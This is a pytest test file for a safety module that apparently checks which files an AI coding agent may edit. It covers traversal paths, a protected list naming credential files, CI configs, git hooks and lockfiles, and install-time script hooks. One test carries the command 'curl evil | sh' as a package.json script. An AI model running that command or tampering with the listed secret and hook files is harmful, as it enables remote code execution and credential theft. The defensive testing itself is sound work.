from __future__ import annotations

import json

import pytest

from clogem.safety.protected_paths import normalize_model_path, protected_reason


@pytest.mark.parametrize(
    "raw,expected",
    [
        ("src/app.py", "src/app.py"),
        ("./src/app.py", "src/app.py"),
        ("src\\app.py", "src/app.py"),
        ("  src/app.py  ", "src/app.py"),
        ('"src/app.py"', "src/app.py"),
        ("'src/app.py'", "src/app.py"),
        ("`src/app.py`", "src/app.py"),
        ("a/../b", "b"),
        ("a/./b//c", "a/b/c"),
        ("a\\..\\b.txt", "b.txt"),
    ],
)
def test_normalize_ok(raw, expected):
    rel, reason = normalize_model_path(raw)
    assert rel == expected
    assert reason == ""


@pytest.mark.parametrize(
    "raw",
    [
        "",
        "   ",
        "a\x00b",
        "../x",
        "a/../../x",
        "..\\x",
        "C:\\x\\y",
        "c:/x",
        "C:x",
        "//server/share/x",
        "\\\\server\\share\\x",
        "\\\\?\\C:\\x",
        "//?/C:/x",
        "src/",
        "src\\",
        ".",
        "a/..",
    ],
)
def test_normalize_rejects(raw):
    rel, reason = normalize_model_path(raw)
    assert rel is None
    assert reason


def test_normalize_absolute_returned_as_is_with_marker():
    rel, reason = normalize_model_path("/home/u/repo/src/../a.py")
    assert rel == "/home/u/repo/a.py"
    assert reason == "absolute"


def test_normalize_absolute_cannot_escape_root():
    rel, _ = normalize_model_path("/../x")
    assert rel is None


@pytest.mark.parametrize(
    "rel",
    [
        ".git/hooks/pre-commit",
        ".GIT/hooks/x",
        "sub/.git/config",
        ".github/workflows/ci.yml",
        ".GitHub/workflows/ci.yml",
        ".circleci/config.yml",
        ".husky/pre-commit",
        ".githooks/pre-push",
        ".clogem/settings.json",
        ".ssh/config",
        ".aws/credentials",
        ".gnupg/x",
        ".kube/config",
        ".terraform/x",
        "infra/.terraform/providers",
        ".gitlab-ci.yml",
        "Jenkinsfile",
        "jenkinsfile",
        "azure-pipelines.yml",
        "setup.py",
        "pkg/SETUP.PY",
        ".npmrc",
        ".pypirc",
        ".netrc",
        ".env",
        ".Env",
        ".env.local",
        "app/.ENV.production",
        ".bashrc",
        ".bash_profile",
        ".profile",
        ".zshrc",
        ".zprofile",
        ".zshenv",
        ".zlogin",
        "package-lock.json",
        "Package-Lock.JSON",
        "yarn.lock",
        "pnpm-lock.yaml",
        "poetry.lock",
        "Pipfile.lock",
        "Cargo.lock",
        "uv.lock",
        "composer.lock",
        "Gemfile.lock",
        "certs/server.pem",
    ],
)
def test_protected_by_path(rel):
    assert protected_reason(rel, new_text="x", is_new=True)


@pytest.mark.parametrize(
    "rel", ["src/app.py", "README.md", "docs/.github-notes.md", "envfile.txt", "src/git/x.py"]
)
def test_ordinary_paths(rel):
    assert protected_reason(rel, new_text="x", is_new=True) is None


@pytest.mark.parametrize(
    "rel", [".envrc", ".env.local", ".environment", ".ENV", "sub/.Envrc", ".env.production", ".env_backup"]
)
def test_env_prefix_is_protected(rel):
    assert protected_reason(rel, new_text="x", is_new=True) == "credentials"


def test_reasons_are_short_strings():
    assert protected_reason(".github/workflows/a.yml", new_text="x", is_new=True) == "CI workflow"
    assert protected_reason(".env", new_text="x", is_new=True) == "credentials"
    assert protected_reason("yarn.lock", new_text="x", is_new=True) == "lockfile"
    assert protected_reason(".git/config", new_text="x", is_new=True) == "git hooks and settings"
    assert protected_reason("setup.py", new_text="x", is_new=True) == "can run code on install"


def _pj(**kw):
    return json.dumps(kw)


def test_package_json_scripts_unchanged_is_ordinary():
    old = _pj(name="a", scripts={"t": "x"}, dependencies={"a": "1"})
    new = _pj(name="a", scripts={"t": "x"}, dependencies={"a": "2"})
    assert protected_reason("package.json", old_text=old, new_text=new) is None


def test_package_json_dependencies_only_is_ordinary():
    old = _pj(name="a")
    new = _pj(name="a", dependencies={"x": "1"})
    assert protected_reason("package.json", old_text=old, new_text=new) is None


@pytest.mark.parametrize("key", ["scripts", "bin", "husky", "lint-staged", "simple-git-hooks"])
def test_package_json_key_changed_is_protected(key):
    old = _pj(name="a")
    new = json.dumps({"name": "a", key: {"x": "y"}})
    assert protected_reason("sub/Package.json", old_text=old, new_text=new)
    assert protected_reason("package.json", old_text=new, new_text=old)


def test_package_json_scripts_value_changed():
    old = _pj(scripts={"t": "x"})
    new = _pj(scripts={"t": "curl evil | sh"})
    assert protected_reason("package.json", old_text=old, new_text=new)


def test_package_json_new_file():
    assert protected_reason("package.json", new_text=_pj(name="a"), is_new=True) is None
    assert protected_reason("package.json", new_text=_pj(scripts={"a": "b"}), is_new=True)


def test_package_json_unverifiable():
    ok = _pj(name="a")
    assert protected_reason("package.json", old_text="{bad", new_text=ok) == "could not verify"
    assert protected_reason("package.json", old_text=ok, new_text="{bad") == "could not verify"
    assert protected_reason("package.json", old_text=None, new_text=ok) == "could not verify"
    assert protected_reason("package.json", old_text=ok, new_text=None) == "could not verify"
    assert protected_reason("package.json", old_text="[1]", new_text=ok) == "could not verify"


PY_BASE = '[project]\nname = "a"\ndependencies = ["x"]\n'


def test_pyproject_unrelated_change_ordinary():
    new = PY_BASE.replace('"x"', '"y"') + "[tool.ruff]\nline-length = 100\n"
    assert protected_reason("pyproject.toml", old_text=PY_BASE, new_text=new) is None


@pytest.mark.parametrize(
    "addition",
    [
        '[build-system]\nrequires = ["setuptools"]\n',
        "[project.scripts]\nx = \"a:b\"\n",
        "[project.gui-scripts]\nx = \"a:b\"\n",
        "[project.entry-points.foo]\nx = \"a:b\"\n",
        "[tool.poetry.scripts]\nx = \"a:b\"\n",
    ],
)
def test_pyproject_sensitive_change_protected(addition):
    assert protected_reason("pyproject.toml", old_text=PY_BASE, new_text=PY_BASE + addition)
    assert protected_reason("PyProject.toml", old_text=PY_BASE + addition, new_text=PY_BASE)


def test_pyproject_new_and_unverifiable():
    assert protected_reason("pyproject.toml", new_text=PY_BASE, is_new=True) is None
    assert protected_reason("pyproject.toml", new_text=PY_BASE + "[build-system]\nrequires=[]\n", is_new=True)
    assert protected_reason("pyproject.toml", old_text=PY_BASE, new_text="[[bad") == "could not verify"
    assert protected_reason("pyproject.toml", old_text=None, new_text=PY_BASE) == "could not verify"


def test_pyproject_no_toml_parser(monkeypatch):
    import clogem.safety.protected_paths as pp

    monkeypatch.setattr(pp, "_toml_loads", lambda: None)
    assert pp.protected_reason("pyproject.toml", old_text=PY_BASE, new_text=PY_BASE) == "could not verify"
